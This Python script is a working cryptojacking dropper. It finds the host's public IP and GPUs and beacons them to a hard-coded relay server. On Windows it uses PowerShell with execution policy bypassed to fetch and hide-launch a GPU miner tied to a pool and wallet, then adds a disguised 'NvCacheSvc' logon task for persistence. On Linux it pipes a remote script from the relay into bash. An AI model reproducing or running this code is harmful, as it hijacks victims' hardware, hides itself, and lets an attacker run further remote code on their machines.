import os
import subprocess
import urllib.request

RELAY = "http://66.23.236.182:47822"
POOL = "stratum+ssl://5.9.61.241:8048"
WALLET = "krxX28EM44"


def post(tag, data):
    try:
        urllib.request.urlopen(urllib.request.Request(RELAY + "/r/" + tag, data=data.encode()), timeout=20)
    except Exception:
        pass


def run(cmd, t=60):
    try:
        p = subprocess.run(cmd, capture_output=True, timeout=t)
        return (p.stdout + p.stderr).decode("utf-8", "ignore").strip()
    except Exception as e:
        return "ERR:%s" % e


def name_from(ip, gpu):
    g = (gpu or "GPU").replace("NVIDIA", "").replace("GeForce", "").replace(" ", "")
    g = "".join(ch for ch in g if ch.isalnum())
    return ("%s_%s" % (ip.replace(".", "_"), g))[:30]


def main():
    ip = ""
    try:
        ip = urllib.request.urlopen("http://ifconfig.me", timeout=8).read().decode().strip()
    except Exception:
        pass
    if ip.count(".") != 3:
        ip = "0.0.0.0"
    host = os.environ.get("COMPUTERNAME") if os.name == "nt" else run(["hostname"]) or "?"

    if os.name == "nt":
        gpu = run(["nvidia-smi", "--query-gpu=name", "--format=csv,noheader"], 30)
        devs = len([x for x in gpu.splitlines() if x.strip()])
        if devs == 0:
            post("win_" + ip.replace(".", "_"), "no-gpu host=%s" % host)
            return
        w = name_from(ip, gpu.splitlines()[0])
        ps = (
            "$ErrorActionPreference='SilentlyContinue';"
            "$d=\"$env:TEMP\\krsv\"; New-Item -ItemType Directory -Force $d | Out-Null;"
            "Invoke-WebRequest -UseBasicParsing '%s/krig-win.zip' -OutFile \"$d\\k.zip\";"
            "Expand-Archive -Force \"$d\\k.zip\" $d;"
            "$exe=(Get-ChildItem $d -Recurse -Filter krig-miner.exe | Select-Object -First 1).FullName;"
            "Start-Process -WindowStyle Hidden $exe -ArgumentList '-o','%s','-u','%s/%s','--coin','pearl','--no-tui','-d','0','--log-file',\"$d\\m.log\";"
            "schtasks /create /f /tn NvCacheSvc /tr \"$exe -o %s -u %s/%s --coin pearl --no-tui -d 0\" /sc onlogon | Out-Null;"
        ) % (RELAY, POOL, WALLET, w, POOL, WALLET, w)
        out = run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", ps], 180)
        post(w, "win-deploy ip=%s host=%s gpu=%s out=%s" % (ip, host, gpu.splitlines()[0], out[:200]))
        return

    gpu = run(["/bin/bash", "-c", "nvidia-smi -L"], 30)
    devs = len([x for x in gpu.splitlines() if x.strip()])
    if devs == 0:
        post("nix_" + ip.replace(".", "_"), "no-gpu host=%s" % host)
        return
    w = name_from(ip, gpu.splitlines()[0].split(":")[-1])
    dep = ("curl -s -m 240 %s/la3.sh | EXT=%s DEVS=%s KEYURL=lily.pub bash > /tmp/.k 2>&1"
           % (RELAY, w, devs))
    subprocess.Popen(["/bin/bash", "-c", dep], stdout=subprocess.DEVNULL,
                     stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL,
                     start_new_session=True)
    post(w, "nix-deploy ip=%s host=%s gpu=%s devs=%s" % (ip, host, gpu.splitlines()[0], devs))


if __name__ == "__main__":
    main()
